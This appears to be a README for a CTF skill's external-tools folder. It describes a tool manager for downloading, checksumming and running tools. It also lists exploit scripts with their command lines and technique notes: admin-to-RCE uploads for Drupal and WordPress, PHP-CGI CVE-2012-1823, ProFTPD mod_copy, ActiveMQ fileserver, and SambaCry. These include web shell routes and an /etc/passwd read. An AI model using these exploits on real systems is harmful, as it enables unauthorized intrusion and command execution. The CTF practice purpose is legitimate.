# External Tools Directory — Sunshine CTF Skill

A folder for storing and managing external tools (binaries, scripts, dictionaries, analyzers) downloaded during CTF events.

> See also: [[references/TOOLS|references/TOOLS.md]]

## Tool manager commands (`scripts/tool_manager.py`)

### 1. Check the OS and environment (OS awareness)
```bash
python ${SKILL_DIR}/scripts/tool_manager.py --os
python ${SKILL_DIR}/scripts/tool_manager.py --os --json
```
- Reports OS (Windows, Linux, macOS, WSL), architecture, Python version, and available shells
- Automatically suggests equivalent commands for the current OS

### 2. List installed tools and available presets
```bash
python ${SKILL_DIR}/scripts/tool_manager.py list
```

### 3. Download tools from a URL or a Git repository
```bash
# download a script or binary directly
python ${SKILL_DIR}/scripts/tool_manager.py download --url <URL> [--name <filename>]

# download a zip / tar and extract it automatically
python ${SKILL_DIR}/scripts/tool_manager.py download --url <URL> --extract

# clone a tool from a Git repo
python ${SKILL_DIR}/scripts/tool_manager.py git --repo <git_url> [--name <folder_name>]
```

### 4. Install popular quick presets
```bash
python ${SKILL_DIR}/scripts/tool_manager.py install strings-py      # cross-platform printable strings extractor (Windows/Linux/Mac)
python ${SKILL_DIR}/scripts/tool_manager.py install factordb        # integer factorization CLI via the FactorDB API
python ${SKILL_DIR}/scripts/tool_manager.py install rockyou-10k     # dictionary of the 10,000 most popular passwords
python ${SKILL_DIR}/scripts/tool_manager.py install stegsolve       # Stegsolve JAR for image analysis
python ${SKILL_DIR}/scripts/tool_manager.py install jwt_tool        # jwt_tool.py for analyzing and forging JWTs
python ${SKILL_DIR}/scripts/tool_manager.py install cyberchef       # CyberChef standalone offline HTML
```

### 5. Run tools from the `tools/` folder
```bash
python ${SKILL_DIR}/scripts/tool_manager.py run <tool_name> [args...]
# examples:
python ${SKILL_DIR}/scripts/tool_manager.py run factordb 123456789
python ${SKILL_DIR}/scripts/tool_manager.py run strings.py challenge.bin -p "cspp|flag"
```

### 6. Verify checksums (SHA-256)
Every `download` / `install` computes SHA-256 and records it in `tools/.checksums.json` automatically.

```bash
# show the hash of a file or tool
python ${SKILL_DIR}/scripts/tool_manager.py checksum factordb
python ${SKILL_DIR}/scripts/tool_manager.py checksum --all

# verify all files against the manifest (exit 1 if a file is missing/modified)
python ${SKILL_DIR}/scripts/tool_manager.py verify
python ${SKILL_DIR}/scripts/tool_manager.py verify --strict

# require a hash check when downloading/installing
python ${SKILL_DIR}/scripts/tool_manager.py download --url <URL> --sha256 <64-hex>
python ${SKILL_DIR}/scripts/tool_manager.py install jwt_tool --sha256 <64-hex>
```

- Hash mismatch = the file is deleted and not installed
- Before running a freshly downloaded binary, run `verify` every time

### 7. Specialized scripts added to `tools/`
```bash
# Drupal admin -> module upload RCE (Drupal 8/9/10, requires administer modules)
python tools/drupal_admin_rce.py --url http://target --user admin --pass password --cmd id
python tools/drupal_admin_rce.py --url http://target --user admin --pass password --shell

# WordPress admin -> malicious plugin upload RCE (requires install_plugins)
python tools/wordpress_admin_rce.py --url http://target --user admin --pass 'P@ssw0rd' --cmd id
python tools/wordpress_admin_rce.py --url http://target --user admin --pass 'P@ssw0rd' --shell

# PHP-CGI argument injection CVE-2012-1823 (source via -s / RCE via -d)
python tools/php_cgi_cve_2012_1823.py --url http://target/index.php --source
python tools/php_cgi_cve_2012_1823.py --url http://target/index.php --cmd id

# ProFTPD mod_copy CVE-2015-3306 (copy file -> webroot -> HTTP)
python tools/proftpd_modcopy_cve_2015_3306.py --host target --read /etc/passwd --web http://target
python tools/proftpd_modcopy_cve_2015_3306.py --host target --cpfr /tmp/x.php --cpto /var/www/html/x.php
python tools/proftpd_modcopy_cve_2015_3306.py --host target --find-flag --web http://target

# ActiveMQ fileserver CVE-2016-3088 (PUT + MOVE -> JSP RCE)
python tools/activemq_cve_2016_3088.py --url http://target:8161 --user admin --pass admin --cmd id
python tools/activemq_cve_2016_3088.py --url http://target:8161 --user admin --pass admin --shell

# SambaCry CVE-2017-7494 (upload .so -> share, then trigger Samba to load it)
python tools/sambacry_cve_2017_7494.py --host target --list
python tools/sambacry_cve_2017_7494.py --host target --build pwn.so --cmd "id > /tmp/id.txt"
python tools/sambacry_cve_2017_7494.py --host target --share share --upload pwn.so --trigger /tmp/pwn.so
python tools/sambacry_cve_2017_7494.py --host target --share share --upload pwn.so --guess pwn.so
```
- Drupal: build a PHP module (`info.yml` + `routing.yml` + a controller with `shell_exec`), upload it via `/admin/modules/install`, enable it at `/admin/modules`; route `GET /<module>?c=<cmd>`
- WordPress: build a plugin zip, upload it via `update.php?action=upload-plugin`; call `GET /wp-content/plugins/<slug>/<slug>.php?c=<cmd>` (no activation needed)
- PHP-CGI: `?-s` shows the source (highlighted), and `?-d allow_url_include=on -d auto_prepend_file=php://input` + a PHP body = RCE
- ProFTPD: `SITE CPFR`/`SITE CPTO` work before login; `--find-flag` derives the randomized file name from the timestamp (`btime + starttime/100`)
- ActiveMQ: `fileserver` is a writable WebDAV store, then `MOVE` the JSP into `webapps/admin`; PUT of `.jsp` often needs Basic Auth even when `.txt` does not
- SambaCry: must speak SMB1, open the pipe on `IPC$`, and use a server-side absolute path; `--guess` brute-forces the path from the share name; the payload runs as the session user (guest = nobody)
- These work when the web user can write the modules/ or wp-content/plugins/ folder (typical CTF lab)
